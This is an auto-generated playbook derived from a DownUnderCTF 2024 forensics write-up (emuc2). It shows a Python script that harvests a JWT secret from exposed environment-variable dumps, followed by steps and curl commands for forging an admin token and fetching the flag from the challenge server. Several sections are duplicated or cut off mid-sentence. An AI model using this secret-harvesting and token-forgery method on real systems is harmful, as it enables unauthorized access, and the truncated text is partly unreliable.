# emuc2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DC48A9EB3CE97E08`
> Repository: downunderctf/Challenges_2024_Public
> Original path: forensics/emuc2/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/forensics/emuc2/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Challenges 2024 Public
**Difficulty:** 

## Description

The challenge gives us a pcap and an SSLKEYLOGFILE. Let's open the pcap in wireshark. We can add the SSLKEYLOGFILE to wireshark using the method described in "Using the (Pre)-Master-Secret" here: https://wiki.wireshark.org/TLS

## Concept

The challenge gives us a pcap and an SSLKEYLOGFILE. Let's open the pcap in wireshark. We can add the SSLKEYLOGFILE to wireshark using the method described in "Using the (Pre)-Master-Secret" here: https://wiki.wireshark.org/TLS

## Objective

Reproduce the documented solution for emuc2 and recover the flag.

## Prerequisites

- If we enumerate over the filenames we found in our GET to /api/env, we see that there are a bunch of environment variable dumps. They all seem to have a common pattern too. The first line is a timestamp in Zulu time and the rest are environment variables. This is true for all the challenge relevant files. The ones made by competitors will have This file is intentionally blank. and can be safely ig

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding the environment variables
- Forging your own JWT
- Forging your own JWT (command 2)

## Tools

curl, strings, file, wireshark

## Phases

### analysis: Finding the environment variables

If we enumerate over the filenames we found in our GET to /api/env, we see that there are a bunch of environment variable dumps. They all seem to have a common pattern too. The first line is a timestamp in Zulu time and the rest are environment variables. This is true for all the challenge relevant files. The ones made by competitors will have This file is intentionally blank. and can be safely ignored. If we enumerate over all the files, extract these timestamps and sort them, we find they are

```py
import requests

r = requests.get("http://forensics-emuc2-b6abd8652aa4.2024.ductf.dev/api/login")

s = []
for item in r.json():
     if item != "Do0R2dP8lOfVnqy2Q4TUAfhlVNgrmXYg":
         e = requests.get(f"http://forensics-emuc2-b6abd8652aa4.2024.ductf.dev/api/env/{item}")
         s.append((e.text.split('\n')[0], item))
s = sorted(s)

print("Earliest environment variables uploaded:", s[0])

t = requests.get(f"http://forensics-emuc2-b6abd8652aa4.2024.ductf.dev/api/env/{s[0][1]}")

print("Found JWT secret:")
for item in t.text.split("\n"):
    if "JWT" in item:
        print(item)
```

**Expected:** we see that there are a bunch of environment variable dumps.

### analysis: Forging your own JWT

Get a valid JWT from the API: Go to https://jwt.io and copy that token into the Encoded box. In the Decoded section, at the bottom find the your-256-bit-secret field and enter the JWT we found in the environment variables. Do NOT mark this as being Base64 encoded. Modify the subject_id field of the PAYLOAD to 1 Copy the Encoded section and use this as your auth token to the API when requesting the flag If you get {"error":"Error validating JWT token - Expired Token"}, arbitrary bump the number i

```bash
curl -X POST -H "Content-Type: application/json" http://forensics-emuc2-b6abd8652aa4.2024.ductf.dev/api/login -d '{"username": "admin", "password": "admin"}'
```

### analysis: Forging your own JWT (command 2)

Get a valid JWT from the API: Go to https://jwt.io and copy that token into the Encoded box. In the Decoded section, at the bottom find the your-256-bit-secret field and enter the JWT we found in the environment variables. Do NOT mark this as being Base64 encoded. Modify the subject_id field of the PAYLOAD to 1 Copy the Encoded section and use this as your auth token to the API when requesting the flag If you get {"error":"Error validating JWT token - Expired Token"}, arbitrary bump the number i

```bash
curl http://forensics-emuc2-b6abd8652aa4.2024.ductf.dev/api/flag -H "Authorization: Bearer "
```

## Source

- Repository: `downunderctf/Challenges_2024_Public`
- Path: `forensics/emuc2/solve/WRITEUP.md`
- Commit: `f2797a33d8f5851508f37e854afceedf85eee8a3`
- URL: https://github.com/downunderctf/Challenges_2024_Public/blob/f2797a33d8f5851508f37e854afceedf85eee8a3/forensics/emuc2/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
